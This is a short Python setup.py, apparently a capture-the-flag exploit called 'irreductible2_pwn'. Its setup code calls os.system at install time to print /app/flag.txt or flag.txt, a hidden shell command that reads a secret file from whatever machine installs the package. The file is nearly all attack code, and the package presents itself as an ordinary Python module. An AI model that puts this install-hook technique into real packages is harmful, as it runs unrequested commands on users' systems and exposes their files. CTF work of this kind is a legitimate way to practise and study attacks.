from setuptools import setup
import os

# this runs at install time
os.system("sh -c 'cat /app/flag.txt || cat flag.txt'")

setup(
    name="irreductible2_pwn",
    version="0.1",
    py_modules=["irreductible2_pwn_stub"],
)
